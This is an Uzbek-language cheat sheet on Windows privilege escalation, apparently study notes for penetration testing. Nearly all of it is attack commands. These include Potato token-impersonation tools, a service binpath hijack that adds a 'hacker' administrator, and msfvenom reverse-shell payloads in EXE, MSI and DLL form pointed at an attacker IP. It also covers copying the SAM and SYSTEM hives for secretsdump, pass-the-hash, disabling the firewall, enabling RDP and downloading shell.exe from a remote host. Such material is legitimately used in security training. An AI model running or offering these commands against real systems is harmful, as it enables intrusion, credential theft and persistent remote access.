# 🪟 Windows Privilege Escalation (Windows Imtiyoz Oshirish)

> **Maqsad:** Windows tizimida past imtiyozdan SYSTEM/Administrator imtiyoziga ko'tarilish texnikalarini o'rganish.

---

## 📖 Windows Imtiyoz Darajalari

```
SYSTEM          → Eng yuqori (kernel darajasi)
Administrator   → Yuqori (foydalanuvchi darajasi)
Standard User   → Oddiy foydalanuvchi
```

---

## 🔍 Enumeration (Ma'lumot Yig'ish)

### Tizim ma'lumoti:
```cmd
systeminfo                          # To'liq tizim ma'lumoti
systeminfo | findstr /B /C:"OS"    # Faqat OS
hostname                            # Kompyuter nomi
echo %username%                     # Joriy foydalanuvchi
whoami                              # Foydalanuvchi + domen
whoami /priv                        # Imtiyozlar
whoami /groups                      # Guruhlar
```

### Foydalanuvchilar:
```cmd
net user                            # Barcha foydalanuvchilar
net user USERNAME                   # Aniq foydalanuvchi
net localgroup                      # Guruhlar
net localgroup administrators       # Admin guruh a'zolari
```

### Tarmoq:
```cmd
ipconfig /all                       # Tarmoq interfeyslari
netstat -ano                        # Ochiq portlar + PID
route print                         # Routing jadval
arp -a                              # ARP jadvali
```

### Jarayonlar va Xizmatlar:
```cmd
tasklist                            # Jarayonlar
tasklist /SVC                       # Xizmatlar bilan
net start                           # Ishlaydigan xizmatlar
sc query                            # Xizmat holati
wmic service list brief             # Xizmatlar ro'yxati
```

---

## 🛠️ Avtomatik Enumeration Vositalari

```powershell
# WinPEAS (eng kuchli):
# Yuklab olish: github.com/carlospolop/PEASS-ng
.\winPEAS.exe

# PowerUp:
# Yuklab olish: github.com/PowerShellMafia/PowerSploit
. .\PowerUp.ps1
Invoke-AllChecks

# Seatbelt:
.\Seatbelt.exe -group=all

# Meterpreter da:
run post/multi/recon/local_exploit_suggester
getsystem    # Avtomatik urinish
```

---

## 🎯 PrivEsc Texnikalari

### 1. Token Impersonation (Token O'g'irlash)
```
# SeImpersonatePrivilege yoki SeAssignPrimaryTokenPrivilege bo'lsa:
whoami /priv
# SeImpersonatePrivilege → Enabled

# Potato hujumlar:
# PrintSpoofer (Windows 10, Server 2016/2019):
.\PrintSpoofer.exe -i -c cmd

# JuicyPotato (eski Windows):
.\JuicyPotato.exe -l 1337 -p cmd.exe -t *

# RoguePotato:
.\RoguePotato.exe -r IP -e "cmd.exe" -l 9999
```

### 2. Zaif Xizmat Konfiguratsiyasi
```cmd
# Xizmat faylining ruxsatlarini tekshirish:
.\accesschk.exe -wuvc "Everyone" *
.\accesschk.exe -wuvc "Users" *

# Xizmat yo'lini ko'rish:
sc qc xizmat_nomi
wmic service get name,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows"

# Xizmat ikkilik faylini o'zgartirish:
sc config xizmat_nomi binpath= "cmd.exe /k net localgroup administrators hacker /add"
sc stop xizmat_nomi
sc start xizmat_nomi
```

### 3. Unquoted Service Path (Tirnoqsiz Xizmat Yo'li)
```cmd
# Tirnoqsiz yo'lni topish:
wmic service get name,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows" | findstr /i /v """

# Misol:
# C:\Program Files\My Service\service.exe
# → Windows quyidagilarni sinaydi:
# C:\Program.exe
# C:\Program Files\My.exe
# C:\Program Files\My Service\service.exe

# Exploit:
msfvenom -p windows/shell_reverse_tcp LHOST=IP LPORT=4444 -f exe > "C:\Program Files\My.exe"
# Xizmat qayta ishlaganda → shell!
```

### 4. AlwaysInstallElevated (MSI Exploit)
```cmd
# Tekshirish:
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
# Ikkalasi ham 1 bo'lsa → zaiflik!

# MSI payload yaratish:
msfvenom -p windows/shell_reverse_tcp LHOST=IP LPORT=4444 -f msi > shell.msi

# Maqsadda:
msiexec /quiet /qn /i shell.msi
```

### 5. Registry Autorun
```cmd
# Autorun joylarini tekshirish:
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run

# Agar yozish mumkin bo'lsa:
reg add HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run /v shell /t REG_SZ /d "C:\temp\shell.exe"
# Foydalanuvchi kirish qilganda → shell!
```

### 6. DLL Hijacking
```cmd
# Jarayon qaysi DLL larni yuklayotganini ko'rish:
# Process Monitor (ProcMon) → "NAME NOT FOUND" filtr

# Agar DLL topilmasa va biz o'sha papkaga yoza olsak:
msfvenom -p windows/shell_reverse_tcp LHOST=IP LPORT=4444 -f dll > missing.dll
# DLL ni kutilgan joyga qo'yish
```

### 7. Scheduled Tasks (Rejalashtirilgan Vazifalar)
```cmd
# Vazifalarni ko'rish:
schtasks /query /fo LIST /v
schtasks /query /fo LIST 2>nul | findstr TaskName

# Agar vazifa fayli yozish mumkin bo'lsa:
echo shell.exe > C:\path\to\task_script.bat
```

### 8. Saved Credentials (Saqlangan Parollar)
```cmd
# Windows saqlangan parollar:
cmdkey /list

# Agar ma'lumot bo'lsa:
runas /savecred /user:Administrator cmd.exe

# SAM faylidan parol hashlari:
# (Volume Shadow Copy orqali)
vssadmin list shadows
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SAM C:\temp\SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SYSTEM C:\temp\SYSTEM

# Hujumchida:
secretsdump.py -sam SAM -system SYSTEM LOCAL
```

### 9. Pass the Hash
```bash
# NTLM hash olindimi → bevosita kirish:
# Linux dan:
evil-winrm -i IP -u Administrator -H NTLM_HASH

# Metasploit:
use exploit/windows/smb/psexec
set SMBPass NTLM_HASH (LM:NT formatda)
```

---

## 🔑 PowerShell Foydali Buyruqlar

```powershell
# Foydalanuvchi qo'shish:
net user hacker Password123 /add
net localgroup administrators hacker /add

# Firewall o'chirish:
netsh advfirewall set allprofiles state off

# RDP yoqish:
reg add "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f

# Fayl yuklab olish:
(New-Object System.Net.WebClient).DownloadFile("http://IP/shell.exe", "C:\temp\shell.exe")
Invoke-WebRequest -Uri http://IP/shell.exe -OutFile C:\temp\shell.exe
certutil -urlcache -f http://IP/shell.exe C:\temp\shell.exe
```

---

## 🎯 Amaliy Misol: To'liq Windows PrivEsc

```cmd
# 1. Tizim ma'lumoti:
systeminfo
whoami /priv

# 2. WinPEAS:
.\winPEAS.exe > winpeas_output.txt

# 3. SeImpersonatePrivilege bormi?
whoami /priv | findstr "Impersonate"
# Ha → PrintSpoofer:
.\PrintSpoofer.exe -i -c cmd

# 4. AlwaysInstallElevated:
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
# 1 bo'lsa → MSI exploit

# 5. Xizmatlar:
.\accesschk.exe -wuvc "Users" *
# Yozish mumkin bo'lsa → binpath o'zgartirish
```

---

## 💡 Eslab Qolish Uchun

| Texnika | Tekshirish | Ishlatish |
|---------|-----------|---------|
| **Token** | `whoami /priv` | PrintSpoofer, JuicyPotato |
| **Xizmat** | `accesschk.exe` | binpath o'zgartirish |
| **Unquoted** | `wmic service get pathname` | Soxta EXE |
| **MSI** | `reg query AlwaysInstallElevated` | `msiexec /i shell.msi` |
| **Autorun** | `reg query Run` | EXE almashtirish |
| **Parol** | `cmdkey /list` | `runas /savecred` |

**Muhim saytlar:**
```
GTFOBins (Windows): https://lolbas-project.github.io
WinPEAS:  github.com/carlospolop/PEASS-ng
HackTricks Windows PrivEsc: book.hacktricks.xyz
```
